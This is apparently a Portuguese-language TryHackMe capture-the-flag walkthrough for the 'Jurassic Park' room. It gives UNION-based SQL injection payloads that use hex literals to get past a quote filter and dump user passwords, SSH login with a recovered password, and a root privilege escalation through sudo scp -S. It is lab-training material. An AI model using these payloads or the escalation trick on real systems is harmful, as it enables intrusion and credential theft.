# Jurassic Park

Sala: [Jurassic Park](https://tryhackme.com/room/jurassicpark) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie somente a **Lab Machine** e conecte a Kali local à VPN do TryHackMe. Use o IP da instância no lugar de `<IP>`. O reconhecimento deve mostrar HTTP na porta 80 e SSH na 22:

```bash
IP='<IP>'
nmap -Pn -sV -p22,80 "$IP"
curl -s "http://$IP/shop.php" | grep -o 'item.php?id=[0-9]*'
```

Os pacotes da loja levam a `/item.php?id=...`. O parâmetro `id` é numérico, então os testes de SQL injection não precisam de aspas. A página bloqueia alguns caracteres e palavras, mas aceita `ORDER BY` e `UNION SELECT`. O [auxiliar](scripts/jurassic_sqli.py) envia os valores de `id` com codificação de URL e extrai o texto relevante do HTML; usa somente a biblioteca padrão do Python.

## Tarefa 1, pergunta 2 - How many columns does the table have?

Compare uma ordenação por cinco colunas com outra por seis:

```bash
python3 scripts/jurassic_sqli.py "$IP" '1 order by 5' '1 order by 6'
```

A primeira consulta preserva o pacote; a segunda devolve `Unknown column '6' in 'order clause'`. Confirme também quais posições aparecem na resposta com `0 union select 1,2,3,4,5`: o número 2 surge no título, 3 no preço, 4 na descrição e 5 na contagem.

Resposta: `...`

## Tarefa 1, pergunta 1 - What is the name of the SQL database serving the shop information?

Use uma posição refletida para obter `database()` sem depender de uma linha legítima da loja (`id=0`):

```bash
python3 scripts/jurassic_sqli.py "$IP" \
  '0 union select 1,database(),version(),4,5'
```

O título do pacote passa a exibir o banco atual. O preço mostra a versão do MySQL, que confirma o efeito da injeção.

Resposta: `p...`

## Tarefa 1, pergunta 4 - What is Dennis' password?

Enumere as tabelas do banco identificado e as colunas de `users`. O literal `0x7573657273` é a palavra `users` em hexadecimal e dispensa aspas, que a página filtra:

```bash
python3 scripts/jurassic_sqli.py "$IP" \
  '0 union select 1,group_concat(table_name),3,4,5 from information_schema.tables where table_schema=database()' \
  '0 union select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_name=0x7573657273'
```

Extraia pares `id:password`, sem inserir a palavra filtrada `username` na requisição. Teste as senhas obtidas contra a conta `dennis` no SSH da **mesma instância**; a que autenticar é a resposta. Evite guardar a senha fora do laboratório.

```bash
python3 scripts/jurassic_sqli.py "$IP" \
  '0 union select 1,group_concat(id,0x3a,password),3,4,5 from users'
ssh dennis@"$IP"
```

Resposta: `ih8...`

## Tarefa 1, pergunta 3 - What is the system version?

Depois de autenticar como Dennis, confirme a distribuição e a versão do sistema operacional. Use a distribuição e os dois primeiros componentes da versão, como pede o formato da questão:

```bash
lsb_release -is
lsb_release -rs
```

Resposta: `Ubu...`

## Tarefa 1, pergunta 5 - What are the contents of the first flag?

No diretório inicial de Dennis, leia o arquivo indicado pelo nome e confira que a última linha é a flag solicitada:

```bash
pwd
cat ~/flag1.txt
```

Resposta: `b89...`

## Tarefa 1, pergunta 6 - What are the contents of the second flag?

O histórico do Vim de Dennis registra caminhos de arquivos abertos anteriormente. Use a referência à segunda flag para localizar o arquivo no sistema e então leia seu conteúdo:

```bash
grep -a -i 'flag' ~/.viminfo
cat /boot/grub/fonts/flagTwo.txt
```

Resposta: `96c...`

## Tarefa 1, pergunta 7 - What are the contents of the third flag?

Examine o histórico de comandos de Dennis. A linha rotulada `Flag3:` contém o valor pedido, antes das tentativas de usar `scp`:

```bash
cat ~/.bash_history
```

Resposta: `b49...`

## Tarefa 1, pergunta 8 - There is no fourth flag.

A sala dispensa uma entrada para esta questão. Clique em **Check** e confirme que a tarefa foi marcada como correta.

Resposta: sem entrada; clique em **Check**.

## Tarefa 1, pergunta 9 - What are the contents of the fifth flag?

`sudo -l` mostra que Dennis pode executar `/usr/bin/scp` como root sem senha. A opção `-S` do `scp` executa o programa indicado com os mesmos privilégios. Crie um auxiliar **temporário na Lab Machine** que lê somente o arquivo da quinta flag e escreve em `stderr`. O `scp` pode terminar com `lost connection` depois de imprimir a flag; isso é esperado neste uso da opção.

```bash
sudo -l
printf '#!/bin/sh\ncat /root/flag5.txt >&2\n' > /tmp/jp-read.sh
chmod +x /tmp/jp-read.sh
sudo scp -S /tmp/jp-read.sh x x:
rm -f /tmp/jp-read.sh
```

Confira o valor exibido antes da mensagem de desconexão. Depois de responder todas as questões, encerre a Lab Machine.

Resposta: `2a7...`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [jurassic_sqli.py](scripts/jurassic_sqli.py) | Codifica os payloads do parâmetro `id` e reduz o HTML da loja ao texto que revela os resultados da enumeração SQL. |
